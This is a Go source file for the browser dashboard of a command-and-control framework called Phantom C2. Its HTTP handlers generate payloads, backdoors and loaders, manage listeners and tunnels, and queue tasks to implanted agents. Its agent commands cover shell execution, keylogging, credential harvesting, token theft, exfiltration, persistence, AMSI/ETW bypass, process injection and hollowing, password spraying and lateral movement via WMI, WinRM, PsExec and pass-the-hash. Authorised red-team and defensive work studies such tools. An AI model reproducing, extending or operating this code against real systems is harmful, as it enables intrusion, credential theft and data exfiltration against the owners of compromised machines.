package webui

import (
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"sort"
	"strings"
	"time"

	"github.com/phantom-c2/phantom/internal/audit"
	"github.com/phantom-c2/phantom/internal/protocol"
	"github.com/phantom-c2/phantom/internal/server"
	"github.com/phantom-c2/phantom/internal/util"
)

// WebUI serves a full interactive browser-based interface for Phantom C2.
type WebUI struct {
	server   *server.Server
	bindAddr string
	auth     *WebAuth
	tlsCert  string
	tlsKey   string
}

// New creates a new WebUI instance.
func New(srv *server.Server, bindAddr string) *WebUI {
	w := &WebUI{server: srv, bindAddr: bindAddr, auth: NewWebAuth(srv.DB, srv.Config.SMTP, srv.Config.Server.AllowRegistration)}
	// Wire DB to payload history so records survive server restarts
	if srv.DB != nil {
		payloadDB = srv.DB
	}
	return w
}

// SetTLS enables HTTPS for the Web UI with the given cert/key files.
func (w *WebUI) SetTLS(certFile, keyFile string) {
	w.tlsCert = certFile
	w.tlsKey = keyFile
}

// Start launches the web UI HTTP server.
func (w *WebUI) Start() error {
	mux := http.NewServeMux()

	// Auth pages (no auth required)
	mux.HandleFunc("/login", w.auth.HandleLogin)
	mux.HandleFunc("/logout", w.auth.HandleLogout)
	mux.HandleFunc("/signup", w.auth.HandleSignupPage)
	mux.HandleFunc("/api/signup", w.auth.HandleSignup)

	// Password reset (no auth required)
	mux.HandleFunc("/forgot", w.auth.HandleForgot)
	mux.HandleFunc("/api/forgot", w.auth.HandleForgotSubmit)
	mux.HandleFunc("/reset", w.auth.HandleReset)
	mux.HandleFunc("/api/reset", w.auth.HandleResetSubmit)

	// Setup + account endpoints
	mux.HandleFunc("/api/setup", w.auth.HandleSetup)
	mux.HandleFunc("/api/auth/me", w.auth.HandleMe)
	mux.HandleFunc("/api/auth/password", w.auth.AuthMiddleware(w.auth.HandleChangePassword))
	mux.HandleFunc("/api/auth/2fa/status", w.auth.AuthMiddleware(w.auth.Handle2FAStatus))
	mux.HandleFunc("/api/auth/2fa/setup", w.auth.AuthMiddleware(w.auth.Handle2FASetup))
	mux.HandleFunc("/api/auth/2fa/enable", w.auth.AuthMiddleware(w.auth.Handle2FAEnable))
	mux.HandleFunc("/api/auth/2fa/disable", w.auth.AuthMiddleware(w.auth.Handle2FADisable))

	// User management (admin only)
	mux.HandleFunc("/api/users", w.auth.AdminMiddleware(w.handleUsers))
	mux.HandleFunc("/api/users/delete", w.auth.AdminMiddleware(w.handleUserDelete))
	mux.HandleFunc("/api/users/reset", w.auth.AdminMiddleware(w.handleUserReset))
	mux.HandleFunc("/api/users/email", w.auth.AdminMiddleware(w.handleUserEmail))

	// Dashboard (auth required)
	mux.HandleFunc("/", w.auth.RequireRole("viewer", w.handleDashboard))

	// Read API (auth required)
	mux.HandleFunc("/api/agents", w.auth.RequireRole("viewer", w.handleAPIAgents))
	mux.HandleFunc("/api/listeners", w.auth.RequireRole("viewer", w.handleAPIListeners))
	mux.HandleFunc("/api/tasks", w.auth.RequireRole("viewer", w.handleAPITasks))
	mux.HandleFunc("/api/events", w.auth.RequireRole("viewer", w.handleAPIEvents))
	mux.HandleFunc("/api/agent/", w.auth.RequireRole("viewer", w.handleAPIAgentDetail))

	// Action API (auth required)
	mux.HandleFunc("/api/cmd", w.auth.RequireRole("operator", w.handleAPICommand))
	mux.HandleFunc("/api/agent/remove", w.auth.RequireRole("operator", w.handleAgentRemove))

	// Payload generation API (auth required)
	mux.HandleFunc("/api/payload/generate", w.auth.RequireRole("operator", w.handlePayloadGenerate))
	mux.HandleFunc("/api/payload/types", w.auth.RequireRole("viewer", w.handlePayloadTypes))
	mux.HandleFunc("/api/payload/apps", w.auth.RequireRole("viewer", w.handlePayloadAppTemplates))
	mux.HandleFunc("/api/payload/download", w.auth.RequireRole("operator", w.handlePayloadDownload))
	mux.HandleFunc("/api/payload/history", w.auth.RequireRole("viewer", w.handlePayloadHistory))
	mux.HandleFunc("/api/payload/history/delete", w.auth.RequireRole("operator", w.handleDeletePayloadHistory))
	mux.HandleFunc("/api/payload/backdoor", w.auth.RequireRole("operator", w.handleBackdoorGenerate))
	mux.HandleFunc("/api/payload/backdoor/types", w.auth.RequireRole("viewer", w.handleBackdoorTypes))
	mux.HandleFunc("/api/payload/backdoor/binary", w.auth.RequireRole("operator", w.handleBinaryBackdoor))
	mux.HandleFunc("/api/payload/binaries", w.auth.RequireRole("viewer", w.handleListBinaries))
	mux.HandleFunc("/api/payload/binaries/upload", w.auth.RequireRole("operator", w.handleUploadBinary))
	mux.HandleFunc("/api/payload/loader", w.auth.RequireRole("operator", w.handleLoaderGenerate))

	// Listener management API (auth required)
	mux.HandleFunc("/api/listener/create", w.auth.RequireRole("operator", w.handleListenerCreate))
	mux.HandleFunc("/api/listener/start", w.auth.RequireRole("operator", w.handleListenerAction))
	mux.HandleFunc("/api/listener/stop", w.auth.RequireRole("operator", w.handleListenerAction))
	mux.HandleFunc("/api/presets", w.auth.RequireRoleWrite("viewer", "operator", w.handlePresets))

	// SOCKS Tunnel API (auth required)
	mux.HandleFunc("/api/tunnel/start", w.auth.RequireRole("operator", w.handleTunnelStart))
	mux.HandleFunc("/api/tunnel/stop", w.auth.RequireRole("operator", w.handleTunnelStop))
	mux.HandleFunc("/api/tunnel/list", w.auth.RequireRole("viewer", w.handleTunnelList))

	// Loot & advanced features (auth required)
	mux.HandleFunc("/api/loot", w.auth.RequireRole("viewer", w.handleLoot))
	mux.HandleFunc("/api/agent/rename", w.auth.RequireRole("operator", w.handleAgentRename))
	mux.HandleFunc("/api/agent/tags", w.auth.RequireRole("operator", w.handleAgentTags))
	mux.HandleFunc("/api/autotasks", w.auth.RequireRoleWrite("viewer", "operator", w.handleAutoTasks))
	mux.HandleFunc("/api/auditlog", w.auth.RequireRole("viewer", w.handleAuditLog))
	mux.HandleFunc("/api/templates", w.auth.RequireRoleWrite("viewer", "operator", w.handleCmdTemplates))

	// BOF catalog, plugins & lateral movement
	mux.HandleFunc("/api/bof/catalog", w.auth.RequireRole("viewer", w.handleBOFCatalog))
	mux.HandleFunc("/api/plugins", w.auth.RequireRoleWrite("viewer", "operator", w.handlePlugins))
	mux.HandleFunc("/api/transfers", w.auth.RequireRole("viewer", w.handleTransfers))

	// API keys
	mux.HandleFunc("/api/keys", w.auth.RequireRole("admin", w.handleAPIKeys))

	// Task queue
	mux.HandleFunc("/api/taskqueue", w.auth.RequireRole("viewer", w.handleTaskQueue))

	// File upload to agent
	mux.HandleFunc("/api/upload-to-agent", w.auth.RequireRole("operator", w.handleUploadToAgent))

	// New features (auth required)
	mux.HandleFunc("/api/notes", w.auth.RequireRoleWrite("viewer", "operator", w.handleAgentNotes))
	mux.HandleFunc("/api/search", w.auth.RequireRole("viewer", w.handleSearchOutput))
	mux.HandleFunc("/api/operators", w.auth.RequireRole("viewer", w.handleOperators))
	mux.HandleFunc("/api/filebrowser", w.auth.RequireRole("operator", w.handleFileBrowser))
	mux.HandleFunc("/api/screenshot", w.auth.RequireRole("operator", w.handleScreenshotRequest))
	mux.HandleFunc("/api/processlist", w.auth.RequireRole("operator", w.handleProcessList))
	mux.HandleFunc("/api/diagnostics", w.auth.RequireRole("viewer", w.handleDiagnostics))
	mux.HandleFunc("/api/redirector", w.auth.RequireRole("operator", w.handleRedirectorGenerate))
	mux.HandleFunc("/api/webhook", w.auth.RequireRole("admin", w.handleWebhook))
	mux.HandleFunc("/api/webhook/test", w.auth.RequireRole("admin", w.handleWebhookTest))

	// External C2 channel management (auth required)
	mux.HandleFunc("/api/exchannel/list", w.auth.RequireRole("viewer", w.handleExChannelList))
	mux.HandleFunc("/api/exchannel/start", w.auth.RequireRole("operator", w.handleExChannelStart))
	mux.HandleFunc("/api/exchannel/stop", w.auth.RequireRole("operator", w.handleExChannelStop))

	httpServer := &http.Server{
		Addr:         w.bindAddr,
		Handler:      mux,
		ReadTimeout:  30 * time.Second,
		WriteTimeout: 30 * time.Second,
	}

	if w.tlsCert != "" && w.tlsKey != "" {
		return httpServer.ListenAndServeTLS(w.tlsCert, w.tlsKey)
	}
	return httpServer.ListenAndServe()
}

// ──────── Read API ────────

func (w *WebUI) handleAPIAgents(rw http.ResponseWriter, r *http.Request) {
	agents, _ := w.server.AgentMgr.List()
	w.server.AgentMgr.RefreshStatuses()

	// Sort by name for stable ordering — prevents UI flickering
	sort.Slice(agents, func(i, j int) bool {
		return agents[i].Name < agents[j].Name
	})

	type agentResp struct {
		ID       string   `json:"id"`
		Name     string   `json:"name"`
		OS       string   `json:"os"`
		Hostname string   `json:"hostname"`
		Username string   `json:"username"`
		IP       string   `json:"ip"`
		Sleep    string   `json:"sleep"`
		LastSeen string   `json:"last_seen"`
		Status   string   `json:"status"`
		Tags     []string `json:"tags"`
	}

	var resp []agentResp
	for _, a := range agents {
		tags := []string{}
		if a.Tags != "" {
			for _, t := range strings.Split(a.Tags, ",") {
				if t = strings.TrimSpace(t); t != "" {
					tags = append(tags, t)
				}
			}
		}
		resp = append(resp, agentResp{
			ID:       a.ID,
			Name:     a.Name,
			OS:       a.OS,
			Hostname: a.Hostname,
			Username: a.Username,
			IP:       a.ExternalIP,
			Sleep:    fmt.Sprintf("%ds/%d%%", a.Sleep, a.Jitter),
			LastSeen: util.TimeAgo(a.LastSeen),
			Status:   a.Status,
			Tags:     tags,
		})
	}
	if resp == nil {
		resp = []agentResp{}
	}
	writeJSON(rw, resp)
}

func (w *WebUI) handleAPIAgentDetail(rw http.ResponseWriter, r *http.Request) {
	// /api/agent/<name-or-id>
	parts := strings.Split(r.URL.Path, "/")
	if len(parts) < 4 {
		http.Error(rw, "missing agent id", 400)
		return
	}
	agentRef := parts[3]

	a, _ := w.server.AgentMgr.Get(agentRef)
	if a == nil {
		http.Error(rw, "agent not found", 404)
		return
	}

	tasks, _ := w.server.TaskDisp.GetTaskHistory(a.ID)

	type taskItem struct {
		ID     string `json:"id"`
		Type   string `json:"type"`
		Args   string `json:"args"`
		Status string `json:"status"`
		Time   string `json:"time"`
		Output string `json:"output"`
		Error  string `json:"error"`
	}

	var taskList []taskItem
	for _, t := range tasks {
		output := ""
		errStr := ""
		result, _ := w.server.TaskDisp.GetResult(t.ID)
		if result != nil {
			if len(result.Output) > 0 {
				output = string(result.Output)
			}
			errStr = result.Error
		}
		taskList = append(taskList, taskItem{
			ID:     util.ShortID(t.ID),
			Type:   protocol.TaskTypeName(uint8(t.Type)),
			Args:   strings.Join(t.Args, " "),
			Status: protocol.StatusName(uint8(t.Status)),
			Time:   util.TimeAgo(t.CreatedAt),
			Output: output,
			Error:  errStr,
		})
	}

	resp := map[string]interface{}{
		"id":           a.ID,
		"name":         a.Name,
		"os":           a.OS,
		"arch":         a.Arch,
		"hostname":     a.Hostname,
		"username":     a.Username,
		"internal_ip":  a.InternalIP,
		"external_ip":  a.ExternalIP,
		"pid":          a.PID,
		"process_name": a.ProcessName,
		"sleep":        a.Sleep,
		"jitter":       a.Jitter,
		"first_seen":   util.FormatTimestamp(a.FirstSeen),
		"last_seen":    util.FormatTimestamp(a.LastSeen),
		"status":       a.Status,
		"tasks":        taskList,
	}
	writeJSON(rw, resp)
}

// lanIP returns the first non-loopback IPv4 address of this host, falling back
// to 127.0.0.1. It is used to advertise a reachable callback host to the UI.
func lanIP() string {
	if addrs, err := net.InterfaceAddrs(); err == nil {
		for _, a := range addrs {
			if ipn, ok := a.(*net.IPNet); ok && !ipn.IP.IsLoopback() && ipn.IP.To4() != nil {
				ip := ipn.IP.String()
				if !strings.HasPrefix(ip, "10.255.") && !strings.HasPrefix(ip, "169.254.") {
					return ip
				}
			}
		}
	}
	return "127.0.0.1"
}

func (w *WebUI) handleAPIListeners(rw http.ResponseWriter, r *http.Request) {
	listeners := w.server.ListenerMgr.List()
	host := lanIP()

	type listenerResp struct {
		Name   string `json:"name"`
		Type   string `json:"type"`
		Bind   string `json:"bind"`
		Status string `json:"status"`
		Host   string `json:"host"`
	}

	var resp []listenerResp
	for _, l := range listeners {
		status := "stopped"
		if l.IsRunning() {
			status = "running"
		}
		resp = append(resp, listenerResp{
			Name: l.GetName(), Type: strings.ToUpper(l.GetType()), Bind: l.GetBindAddr(), Status: status, Host: host,
		})
	}
	if resp == nil {
		resp = []listenerResp{}
	}
	writeJSON(rw, resp)
}

func (w *WebUI) handleAPITasks(rw http.ResponseWriter, r *http.Request) {
	agents, _ := w.server.AgentMgr.List()

	type taskResp struct {
		ID     string `json:"id"`
		Agent  string `json:"agent"`
		Type   string `json:"type"`
		Args   string `json:"args"`
		Status string `json:"status"`
		Time   string `json:"time"`
		Output string `json:"output"`
	}

	var resp []taskResp
	for _, a := range agents {
		tasks, _ := w.server.TaskDisp.GetTaskHistory(a.ID)
		for _, t := range tasks {
			output := ""
			result, _ := w.server.TaskDisp.GetResult(t.ID)
			if result != nil && len(result.Output) > 0 {
				output = string(result.Output)
				if len(output) > 2000 {
					output = output[:2000] + "..."
				}
			}
			resp = append(resp, taskResp{
				ID: util.ShortID(t.ID), Agent: a.Name,
				Type: protocol.TaskTypeName(uint8(t.Type)), Args: strings.Join(t.Args, " "),
				Status: protocol.StatusName(uint8(t.Status)), Time: util.TimeAgo(t.CreatedAt),
				Output: output,
			})
		}
	}
	if resp == nil {
		resp = []taskResp{}
	}
	writeJSON(rw, resp)
}

func (w *WebUI) handleAPIEvents(rw http.ResponseWriter, r *http.Request) {
	writeJSON(rw, w.server.EventLog)
}

// ──────── Action API (Interactive) ────────

func (w *WebUI) handleAPICommand(rw http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(rw, "POST required", 405)
		return
	}

	body, _ := io.ReadAll(io.LimitReader(r.Body, 1<<20))

	var req struct {
		Agent   string `json:"agent"`
		Command string `json:"command"`
		Args    string `json:"args"`
	}
	if err := json.Unmarshal(body, &req); err != nil {
		writeJSON(rw, map[string]string{"error": "invalid JSON"})
		return
	}

	// Resolve agent
	agent, _ := w.server.AgentMgr.Get(req.Agent)
	if agent == nil {
		writeJSON(rw, map[string]string{"error": "agent not found: " + req.Agent})
		return
	}

	// Inline commands (handled server-side without queuing a task).
	switch strings.ToLower(req.Command) {
	case "help", "?":
		writeJSON(rw, map[string]interface{}{
			"inline": true,
			"output": buildAgentHelpText(agent.Name, agent.OS),
		})
		return
	}

	// Parse command and queue task
	var taskType uint8
	var args []string

	if req.Args != "" {
		args = strings.Fields(req.Args)
	}

	switch strings.ToLower(req.Command) {
	case "shell":
		taskType = protocol.TaskShell
		if req.Args != "" {
			args = []string{req.Args} // Keep full command as one arg
		}
	case "sysinfo":
		taskType = protocol.TaskSysinfo
	case "ifconfig", "ipconfig":
		taskType = protocol.TaskIfconfig
	case "ps":
		taskType = protocol.TaskProcessList
	case "screenshot":
		taskType = protocol.TaskScreenshot
	case "download":
		taskType = protocol.TaskDownload
	case "persist":
		taskType = protocol.TaskPersist
	case "sleep":
		taskType = protocol.TaskSleep
	case "cd":
		taskType = protocol.TaskCd
	case "kill":
		taskType = protocol.TaskKill
	case "upload":
		taskType = protocol.TaskUpload
	case "ad":
		taskType = protocol.TaskAD
	case "evasion":
		taskType = protocol.TaskEvasion
	case "token":
		taskType = protocol.TaskToken
	case "keylog":
		taskType = protocol.TaskKeylog
	case "socks":
		taskType = protocol.TaskSocks
	case "portfwd":
		taskType = protocol.TaskPortFwd
	case "creds":
		taskType = protocol.TaskCreds
	case "location", "gps":
		taskType = protocol.TaskLocation
	case "clipboard":
		taskType = protocol.TaskClipboard
	case "fileget", "grab":
		taskType = protocol.TaskFileGet
	case "pivot":
		taskType = protocol.TaskPivot
	case "lateral", "wmiexec", "winrm", "psexec", "pth":
		taskType = protocol.TaskLateral
		if req.Command != "lateral" {
			args = append([]string{req.Command}, args...)
		}
	case "exfil":
		taskType = protocol.TaskExfil
	case "assembly":
		taskType = protocol.TaskAssembly
	case "initaccess", "portscan", "spray", "netdiscover":
		taskType = protocol.TaskInitAccess
		if req.Command != "initaccess" {
			args = append([]string{req.Command}, args...)
		}
	default:
		// Check for AD commands
		if strings.HasPrefix(req.Command, "ad-") {
			taskType = protocol.TaskAD
			args = append([]string{req.Command}, args...)
		} else {
			// Treat as shell command
			taskType = protocol.TaskShell
			args = []string{req.Command + " " + req.Args}
		}
	}

	task, err := w.server.TaskDisp.CreateTask(agent.ID, taskType, args, nil)
	if err != nil {
		writeJSON(rw, map[string]string{"error": err.Error()})
		return
	}

	// Audit log
	session := w.auth.ValidateRequest(r)
	operator := "unknown"
	if session != nil {
		operator = session.Username
	}
	audit.Add(operator, agent.Name, protocol.TaskTypeName(taskType), req.Command+" "+req.Args)

	writeJSON(rw, map[string]string{
		"status":  "queued",
		"task_id": task.ID,
		"agent":   agent.Name,
		"type":    protocol.TaskTypeName(taskType),
	})
}

// ──────── Dashboard ────────

func (w *WebUI) handleAgentRemove(rw http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(rw, "POST required", 405)
		return
	}
	var req struct {
		ID string `json:"id"`
	}
	json.NewDecoder(r.Body).Decode(&req)
	if req.ID == "" {
		writeJSON(rw, map[string]string{"error": "agent id required"})
		return
	}
	if err := w.server.AgentMgr.Remove(req.ID); err != nil {
		writeJSON(rw, map[string]string{"error": err.Error()})
		return
	}
	writeJSON(rw, map[string]string{"status": "removed"})
}

func (w *WebUI) handleDashboard(rw http.ResponseWriter, r *http.Request) {
	rw.Header().Set("Content-Type", "text/html; charset=utf-8")
	rw.Header().Set("Cache-Control", "no-cache, no-store, must-revalidate")
	rw.Header().Set("Pragma", "no-cache")
	rw.Write([]byte(strings.Replace(dashboardHTML, "<!--FX_ART-->", fxArtSVG, 1)))
}

func writeJSON(rw http.ResponseWriter, data interface{}) {
	rw.Header().Set("Content-Type", "application/json")
	json.NewEncoder(rw).Encode(data)
}

// buildAgentHelpText returns a plain-text command reference for the given
// agent, mirroring the CLI's cmdAgentHelp. OS-specific sections are included
// only when they apply (e.g. AD/Execution on windows/linux, Mobile on
// android/ios), so the operator sees exactly what they can run on the target.
func buildAgentHelpText(name, os string) string {
	var b strings.Builder

	title := fmt.Sprintf("AGENT COMMANDS — %s", name)
	b.WriteString("\n")
	b.WriteString("═══════════════════════════════════════════════════════════\n")
	b.WriteString("  " + title + "\n")
	b.WriteString("═══════════════════════════════════════════════════════════\n\n")

	writeSection := func(header string, rows [][2]string) {
		b.WriteString(" " + header + "\n")
		for _, r := range rows {
			b.WriteString(fmt.Sprintf("    %-30s  %s\n", r[0], r[1]))
		}
		b.WriteString("\n")
	}

	writeSection("Recon & Info", [][2]string{
		{"shell <command>", "Execute a shell command"},
		{"sysinfo", "System / device information"},
		{"ps", "List running processes"},
		{"ifconfig", "Network interfaces"},
		{"cd <path>", "Change directory"},
		{"info", "Show agent details"},
		{"tasks", "Task history for this agent"},
	})

	writeSection("File Operations", [][2]string{
		{"upload <local> <remote>", "Upload file to agent"},
		{"download <path>", "Download file from agent"},
		{"screenshot", "Capture screen"},
	})

	if os == "android" || os == "ios" {
		writeSection("Mobile", [][2]string{
			{"location", "GPS / cell location"},
			{"clipboard", "Clipboard contents"},
			{"fileget <path>", "Base64 file download"},
		})
	}

	if os == "windows" || os == "linux" {
		writeSection("Execution", [][2]string{
			{"assembly <path> [args]", ".NET assembly (Seatbelt, Rubeus)"},
			{"bof <file> [args]", "Beacon Object File (in-memory)"},
			{"shellcode <file>", "Raw shellcode injection"},
			{"inject <pid> <file>", "Remote process injection"},
			{"hollow <exe> <file>", "Process hollowing"},
		})
	}

	writeSection("Credential Access", [][2]string{
		{"creds <all|browser|wifi>", "Harvest credentials"},
		{"token <steal|make|revert>", "Token manipulation (Windows)"},
		{"keylog [seconds]", "Keylogger (default: 30s)"},
	})

	if os == "windows" || os == "linux" {
		writeSection("Lateral & Pivoting", [][2]string{
			{"lateral wmiexec <ip> ...", "WMI execution"},
			{"lateral winrm <ip> ...", "WinRM execution"},
			{"socks <start|stop|list>", "SOCKS5 proxy"},
			{"portfwd <local> <remote>", "TCP port forward"},
			{"pivot <start|stop|list>", "SMB/socket relay"},
		})

		writeSection("Evasion & Persistence", [][2]string{
			{"evasion", "AMSI/ETW bypass + ntdll unhook"},
			{"persist <method>", "Install persistence (12 methods)"},
			{"sleep <sec> [jitter%]", "Change beacon interval"},
		})

		writeSection("Active Directory", [][2]string{
			{"ad-enum-users", "Enumerate domain users"},
			{"ad-enum-groups", "Enumerate domain groups"},
			{"ad-enum-computers", "Enumerate domain computers"},
			{"ad-enum-spns", "Find SPNs (Kerberoast)"},
			{"ad-help", "Full AD command reference"},
		})
	}

	writeSection("Session", [][2]string{
		{"back", "Return to main menu"},
		{"kill", "Terminate the agent"},
	})

	return b.String()
}
